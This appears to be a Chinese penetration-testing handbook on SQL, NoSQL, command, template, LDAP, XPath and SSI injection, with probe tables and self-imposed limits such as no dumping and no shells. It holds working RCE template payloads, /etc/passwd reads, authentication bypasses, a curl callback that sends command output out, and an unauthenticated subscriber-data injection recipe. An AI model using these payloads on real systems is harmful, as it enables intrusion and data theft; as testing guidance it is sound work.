> 进站勾完标准见 `dig-scope` §4.2.1：能看出条数/内容变化的口，每个过滤参都测；只回「请登录」整段 N/A。按栈选探针（JSON/Mongo 操作符、搜索框 ES、Java HQL/SpEL、有模板 SSTI；SQL 面仍走引号/布尔/延时）。405 后换位置不只有换编码。  
> 短表「列表筛选项 OR + total」「邮件订阅 iframe 同目录 list」用标题搜。WooYun 统计 / sqlmap `--os-shell` / `--dump` / 反弹 shell / 英文附件已砍；现场按栈自己变，不靠教材。  
> 本篇覆盖 SQL / NoSQL / 命令 / SSTI / LDAP / XPath / SSI；EL/JNDI/XXE/反序列化/GraphQL/WAF 有专篇，见末尾。来源：class01 `injection-test` / class02 `nosql`、`cmdi`、`ssti`、`EXTRA_INJECTION_TYPES` / class04 `sqli` 等外部库整理；标“来源方”处未在本库逐条复测。

# 注入类漏洞测试手册（SQL / NoSQL / 命令 / SSTI / LDAP / XPath）

## 0. 按栈选探针（先认栈，再喷）

| 栈 / 指纹 | 先打什么 | 不要做什么 |
|---|---|---|
| PHP + MySQL | `'` 报错 / 布尔 / `SLEEP` / `UNION` / `extractvalue` | 别对每个 path 喷 `'`；别 `--dump` |
| ASP.NET + MSSQL/Oracle | `'`、`WAITFOR DELAY`、`CONVERT`、`information_schema` | 别堆叠写库、别 `xp_cmdshell` |
| JSP / `.do` / `.action` + Oracle/MySQL | `'`、`dbms_pipe.receive_message`、HQL/SpEL | 别把 HQL 当 SQL 硬套 |
| JSON API + ORM | 操作符 / 类型混淆 / ORM filter | 别只喷引号；先看字段类型 |
| Node + MongoDB | `$ne` / `$gt` / `$regex` / `$where` | `$where` 不是 OS 命令 |
| 搜索/列表 + ES | `OR`+`total` / ES DSL / `$where` | OR 恒真只打一枪，不翻页/导出 |
| 模板渲染 | `{{7*7}}` / `${7*7}` / `<%=7*7%>` / `*{7*7}` | 49 只是探针，不等于 RCE |
| LDAP / XML 登录 | `*)(uid=*` / `' or '1'='1'` | 别拖库；拿认证绕过/1-2 条数据即可 |
| 文件名 / IP / 诊断 / 转换 | `;id` / `\|id` / `$(id)` / 延时 | 不反弹 shell、不写 webshell |

**注入点不只 query：** path / query / body / JSON key 与 value / header（XFF、UA、Referer、sourceip）/ cookie / 排序字段 / 分页 / 文件名 / multipart / GraphQL variables。  
**硬规则：** 基线 → 探针 → 差分；只打有差分面的参；一次只改一个变量；证明即停；不 dump、不写文件、不改删数据。

## SQL 注入

### 列表筛选项 OR + total（ES / 搜索列表）

企业流水、消费、员工名单这类列表，筛的是 `employeeName` / 姓名 / 关键字，回包带 `total` / `totalNum` / `totalSize`，后端经常是 ES 或「能跑一段 SQL 的搜索」。

**这枪很险。** `or (1)=(1)` 在流水/ES 上等于「去掉租户和日期，把全库匹配一遍」。回包 total 上亿是常态，一次查询就能打满集群、拖垮列表、把别的企业流水打到你屏幕上。证明用 **total 数字差分 + 第一条能看出不是自己的** 就停。

1. 先填不存在的串，应空或几条。  
2. 再布尔假：`')and (1)=(2)--` 仍应空（证明能改逻辑，还没放开全库）。  
3. 最后才恒真：`1')or (1)=(1)--+A`（`1=1` 被拦改 `(1)=(1)`）。**只打一枪。** 只看 total，pageSize 保持 1～5。  
4. 空/个位 → 十万、百万、上亿，且第一条是**别的员工/别的企业**流水，才算成。证明到此结束。  
5. **只约束本枪（OR 恒真打 ES/流水全库）：** 同一 payload 不连打/重放，pageSize 不拉满，不点下一页/导出，本枪不用 sqlmap `--dump` / `--risk=3`，不打到删除/更新口。打挂集群不算证明。  
6. 模糊搜索把 `or` 当关键字、或涨出来全是本企业本职可读 → 假点，不报。ES 只吃 Query DSL、这段 SQL 当普通字符串 → 换 DSL/`$where`，别死磕。

这是开场，不是只准打这一条，也**不是**禁止所有注入抽数。UNION / 延时 / 报错 / WAF 编码 / 其它注入口现场按栈自己变；延时比 OR 恒真更安全时优先延时。

### 邮件订阅 iframe 同目录 list（短表有指针）

认：邮件订阅嵌在 iframe 里；同目录 list 的 `key` 当鉴权、拼进 SQL。常见皮是 订阅表单皮 / `alertform.../main/index.php?id=租户`。

打（不登录）：

1. 从 iframe 抄租户 id  
2. 打同目录 `GET /main/list.php?key=`  
3. `key` 被拼进 SQL 当鉴权。`1' OR client_id=租户 LIMIT 1#`（只要这一枪）

算成：回包是该租户订户姓名/邮箱/电话。Wrong Key / 空数组是对照。

假点：没有 list.php；key 走常量比较或预编译。单站没中不删短表这行。不要对全站同皮客户开 FOFA。

### 快速检测 / 探测顺序（按代价）

```
1) 报错：id=1' / id=1" / id=1) / id=1; / id=1-- / id=1#
   看 SQL 报错、DB 类型、框架错误页
2) 布尔：id=1 AND 1=1 vs 1=2；id=1' AND '1'='1 vs '1'='2
3) 算术（数字型）：id=1*1 / id=1-0 / id=2-1
4) 延时：MySQL SLEEP / PG pg_sleep / MSSQL WAITFOR / Oracle dbms_pipe
5) UNION：ORDER BY 探列数 → UNION SELECT null...
6) 报错/堆叠：extractvalue/updatexml、CONVERT、;（只在授权内、只读证明）
```
> 405 后换 query / json / header / path；被 WAF 拦先换位置/编码，见 `waf-bypass.md`。**不要每个 path 喷 `'`**；只回「请登录」且无业务字段 → 整段 N/A。

### 各库最小探针 / 指纹

| 库 | 指纹/报错 | 布尔/延时 | 元数据 |
|---|---|---|---|
| MySQL | `You have an error in your SQL syntax` | `AND SLEEP(5)` / `BENCHMARK` / `IF(1=1,SLEEP(5),0)` | `information_schema.tables`、`database()`、`version()` |
| PostgreSQL | `ERROR: syntax error` / `pg_` | `pg_sleep(5)` / `; SELECT pg_sleep(5)` | `current_database()`、`information_schema` |
| MSSQL | `Unclosed quotation mark` / `Microsoft OLE DB` | `WAITFOR DELAY '0:0:5'` | `information_schema`、`@@version`、`CONVERT` |
| Oracle | `ORA-00942` / `ORA-01756` | `dbms_pipe.receive_message('a',5)` | `dual`、`all_tables`、`user_tables` |
| SQLite | `SQLITE_ERROR` / `sqlite_` | 布尔优先；时间盲用 `randomblob(1000000)` 一枪小值，别拉大 | `sqlite_master` |
| Access | `Microsoft JET Database Engine` | 布尔/时间 | `MSysObjects` |

> 只做**读/差分**证明；`INTO OUTFILE`、`xp_cmdshell`、`COPY ... PROGRAM`、写 webshell 默认不做，确需验证 RCE 按 `src-value` 的高价值苗头、最小无害命令另开。

### ORDER BY / sortColumn 拼接（短表有指针）

**认**：前端 JS 把排序值赋成**带表别名的原始 SQL 列名**（`t.creationtime`），而同项目其他接口传符号名（`creationTime`/`name`）→ 前者可能直接拼进 `ORDER BY`。  
**打**：不用引号，走函数型/子查询：
```
sortColumn=t.creationtime,(select sleep(4))
sortColumn=if(1=1,sleep(4),0)
sortType=DESC,(select sleep(4))       # sortType 常被忽略但同样可注入
sortColumn=col,(select 1              # 故意少右括号：真进 SQL 必报错；被白名单丢弃则正常
```
**判**：基线 65-186ms → 4076ms/4282ms = 延时；结构探针把响应打成 FAILURE/500 = 值真进 SQL。  
**假点**：只测“非法列名被拒/无延迟”就判安全（必须用无引号函数型）；只测 sortColumn 漏 sortType；只测一个接口代表全站。

### 数字型入参：先排除“宽容解析器”，再判注入（来源方实战）

信号：`productId=20131` 与 `0x4EA3`、`020131` 返回同一数据。**先别报注入**，按下面定性：

1. **逐字符允许表**：正常值后追加 `空格 ( ) ' " = > < , . - + * / | % # : ; \ @ ! ~ ^ & $ [ ] { } ? _`，看 400/403。  
2. **trim 语义**：`21765 ` 通过、`21765 AND 1` 400 → trim 后再校验，内部空白拒绝。  
3. **数字字面量语法测绘**：十进制/前导零/`0x`/`+/-` 通过；`abc`、`1a`、`e1`、`1e1`、`TRUE`、`null`、`21765.0`、`0b101`、列名候选拒绝。  
4. **反证**：`Long.parseLong` 不接受 `0x`；`Long.decode` 把 `020131` 当八进制；若只有“自定义数字解析器（正则+十进制/0x）”能解释全部用例 → **不是注入**。  
5. **黄金判据**：输入能改变 SQL 结构（运算符/空白分词/括号/引号/注释/子查询）才是注入；“数字字面量被数据库求值”不是洞。  
6. 同名参数 ≠ 同校验：逐接口测绘，不横向推断；WAF 通过 ≠ 到达业务 SQL。

### 头部 / 日志预认证 SQLi（短表可补）

客户端头（`X-Forwarded-For` / `User-Agent` / `Referer` / `sourceip` / 自定义审计头）可能被拼进日志/审计/风控表。打：头里放 `'` / 布尔 / 延时；看回包报错、响应时间、或 OAST。只证明能改 SQL 结构，不碰日志表数据；报错回显可外带库名/版本即停。  
> 来源方实战线索；未在本库复测。头部注入常是**预认证**面，但别把它当万能；先看回包差分。

### 二阶 / ORM filter 注入

- **二阶**：先存 `'`（昵称/备注/文件名/工单），再在后台报表/导出/审计查询触发；看存后哪个接口把它拼进 SQL。  
- **Django ORM filter**：`User.objects.filter(**request.data)` → `{"password__startswith":"a"}`、`{"author__user__password__startswith":"a"}`；逐字符取 1-2 位证明，不拖库。  
- **Prisma**：`findMany({where:req.body})` → 嵌套 `include/select` 取 `password`；关系遍历越权。  
- **Ransack（Rails）**：`?q[password_cont]=admin`、`q[password_start]=a`；用 count 差分。  
> ORM 过滤链属于注入面；只取证明所需 1-2 条/字符，不 dump。

## NoSQL 注入

### Mongo 登录 / 过滤 bypass

```json
{"username":"admin","password":{"$ne":"invalid"}}
{"username":"admin","password":{"$gt":""}}
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
{"username":"admin","password":{"$regex":".*"}}
```
表单/数组：`username=admin&password[$ne]=invalid`、`username[$ne]=invalid&password[$ne]=invalid`、`username[%24ne]=invalid`。  
**判**：登录成功/拿到会话 = bypass；只返回“参数错误/500”不算。登录框不当业务参。

### 操作符

| 操作符 | 用途 |
|---|---|
| `$ne` / `$gt` / `$gte` / `$lt` | 恒真/绕过比较 |
| `$regex` | 盲注逐字符 |
| `$where` | JS 表达式（逻辑/延时；不是 OS 命令） |
| `$exists` / `$in` | 字段存在/枚举 |
| `$or` / `$and` | 逻辑组合 |

### `$regex` 盲注

```json
{"username":"admin","password":{"$regex":"^a"}}
{"username":"admin","password":{"$regex":"^ab"}}
```
响应差异（成功/失败、长度、时间）做 oracle；**2-3 个字符证明即可**，不跑全字符集/不拖库。

### `$where` JS

```json
{"$where":"this.username=='admin' && this.password.length>0"}
{"$where":"if(this.username=='admin'){var d=new Date();while(new Date()-d<2000){};return true;}else{return false;}"}
```
`$where` 是服务端 JS 逻辑，**不是** OS 命令；Mongo 没有内置 `sleep`，时间盲用忙等，只一枪 2s，别拉长/别并发。只证逻辑/延时，别写成 RCE。

### 聚合 / HPP / CouchDB

- 聚合管道注入：`$match`/`$group` 里塞操作符，改过滤/取字段；看结果集变化。  
- HPP：`?id=1&id[$ne]=2`、query+body 同名；网关/后端取值不一致。  
- CouchDB：`/_all_docs`、`/_users`、`/_config` 未授权；只读枚举，不改配置。  
- 假点：操作符被接受但没出数据/没登录成功；只 500/类型错；公开数据。

## 命令注入

### 拼接符 / 上下文

| 平台 | 分隔符 |
|---|---|
| Linux | `;` `\|` `\|\|` `&&` `&` `$(cmd)` `` `cmd` `` `%0a` |
| Windows | `&` `\|` `\|\|` `&&` `%0a` |

上下文：`ping <ip>`、`convert <file>`、`filename=`、`url=`、诊断/转换/导入/备份/日志页。先确认是**shell 拼接**（`;id`）还是**参数注入**（`--output`/`-o`/`--config`）；参数注入不执行 shell，但可写文件/读文件。

### 盲打

```
时间：; sleep 5 / | sleep 5 / $(sleep 5) / `sleep 5`
Windows：& timeout /T 5 /NOBREAK / & ping -n 5 127.0.0.1 / & waitfor /T 5 x
OAST：; nslookup <token>.dnslog / ; curl http://<collab>/$(id|base64)
```
对照：不带 payload 的基线；5 秒稳定差 = 确认。只打一枪，不连打。

### 过滤绕过

```
空格：${IFS} / $IFS$9 / {cat,/etc/passwd} / cat</etc/passwd / %09
关键字：c'a't / c"a"t / c\at / a=ca;b=t;$a$b / /bin/c?t / /???/??t
编码：echo <base64> | base64 -d | sh（只在授权内，命令用 id/echo 标记）
```
> 不用反弹 shell、不写 webshell、不落 cron/SSH key；证明 `id`/`whoami`/`uname`/标记即可。

## SSTI（服务端模板注入）

### 检测 / 引擎

```
{{7*7}} → 49：Jinja2/Twig/Nunjucks/Handlebars
{{7*'7'}} → 7777777=Jinja2 / 49=Twig
${7*7} → 49：FreeMarker/Velocity/Java EL/Thymeleaf
<%=7*7%> → 49：ERB/EJS
#{7*7} → 49：Ruby/Pug
*{7*7} → 49：Thymeleaf SpEL
@{7*7} → 49：Razor
```
> 49 只是探针；要跟到文件读/命令执行/数据才算出洞。页面把载荷原样反射 = 不是 SSTI。

### Jinja2（Python/Flask）

```
{{config}}                                  # 信息
{{lipsum.__globals__.os.popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')()}}
{{''.__class__.__mro__[1].__subclasses__()}}  # 找 Popen 索引，再 communicate
```
沙箱：`_` 被拦用 `|attr('\x5f\x5fclass\x5f\x5f')`；`.` 被拦用 `[]`；关键字被拦用 hex/unicode。

### Twig / FreeMarker / Velocity / Thymeleaf / ERB

```
Twig:      {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
           {{['id']|map('system')|join}}
FreeMarker:<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
Velocity:  #set($s=$class.inspect("java.lang.Runtime").method.invoke($class.inspect("java.lang.Runtime").type,null))#set($r=$s.exec("id"))
Thymeleaf: __${T(java.lang.Runtime).getRuntime().exec("id")}__::type
ERB:       <%= system('id') %> / <%= `id` %>
```
> 版本/沙箱会变；按现场错误/引擎文档调。只执行 `id`/`echo` 标记，不写 webshell。

### 盲 SSTI / 响应头反射

- 页面不回显 → 找会被写进响应头的参数：下载 `fileName` → `Content-Disposition: filename=<原样>`；看头里是 `49` 还是原文。  
- 布尔/时间/OAST：`{{7*7}}` vs 非法表达式；`{{sleep(5)}}`（引擎支持时）；DNS/HTTP 回调。  
- 假点：只反射原文；只 500；沙箱拒绝且无可读数据；只改前端模板（Angular）不落服务端。

## LDAP / XPath / SSI

### LDAP 注入（登录/搜索）

```
用户名：admin)(&)                  # (&(uid=admin)(&))(password=...)
用户名：*)(uid=*))(|(uid=*        # OR，列全部用户
用户名：admin)(!(&(1=0))          # 逻辑闭合，绕过密码
用户名：admin%00                   # 空字节截断（旧 OpenLDAP）
密码枚举：(&(uid=admin)(password=a*))  # 逐字符 wildcard
```
判：登录成功/返回他人 LDAP 属性；只报“用户名或密码错误”不算。只取 1-2 条证明，不拖库。

### XPath 注入（XML 登录）

```
用户名：admin' or '1'='1
密码：anything' or '1'='1
盲注：' or string-length(//user[1]/password)=6 or '1'='2
      ' or substring(//user[1]/password,1,1)='s' or '1'='2
```
判：登录成功/返回 XML 节点内容；只 500/空不算。

### SSI 注入（.shtml / ssi on）

```
探针：<!--#echo var="DATE_LOCAL"-->
执行：<!--#exec cmd="id"-->
包含：<!--#include virtual="/etc/passwd"-->
```
前提：Apache `mod_include` + `Options +Includes` / Nginx `ssi on` / IIS SSI；只对 .shtml 或 INCLUDES 过滤的页面。只执行 `id`，不写 webshell/不落文件。

## 证据 / 假点 / 红线

| 类型 | 算成 | 不算 |
|---|---|---|
| SQLi | total/条数/内容差分；稳定时间差；报错出库名/版本；UNION 出他主体数据 | 只回 405/500；模糊搜索碰巧命中；数字字面量被求值；WAF 通过但没到 SQL |
| NoSQL | 登录成功/会话；`$regex` 稳定差分出数据 | 操作符被接受但没数据；只 500/类型错；公开数据 |
| 命令 | `id`/`whoami`/`uname` 输出；稳定 5s 时间差；OAST 回调 | 只 500/报错；参数注入没执行；WAF 拦 |
| SSTI | 49 之后再跟到文件读/命令执行/他主体数据 | 只 `{{7*7}}`=49；只反射原文；沙箱拒绝且无数据 |
| LDAP/XPath | 登录成功/他人属性/XML 正文 | 只 500/空；公开数据 |
| SSI | `id` 输出/文件内容 | 只反射指令；SSI 未开 |

**红线：** 不 dump、不 `--os-shell`、不 `xp_cmdshell`、不写文件/webshell、不反弹 shell、不删改数据、不高并发/DoS；只打一枪差分，证明即停。  
**报告：** 落不落只认 `vuln-report-format`；未授权读/IDOR 还过 `src-value` §2.5/§2.6；不把扫描器输出当 PoC。

## 相关模块

- EL/SpEL/OGNL：`el-injection-test.md`；JNDI：`jndi-injection-test.md`
- XXE：`xxe-test.md`；反序列化：`deserialization-test.md`
- GraphQL：`graphql-test.md`；WAF：`waf-bypass.md`
- SSRF：`ssrf-test.md`；上传：`file-upload-test.md`
- 类型杂耍：`type-juggling-test.md`；网关/401/403：`api-gateway-test.md` / `401-403-bypass.md`
- 进站节奏：`dig-scope` §4.2.1；短表：`打穿短表.md`
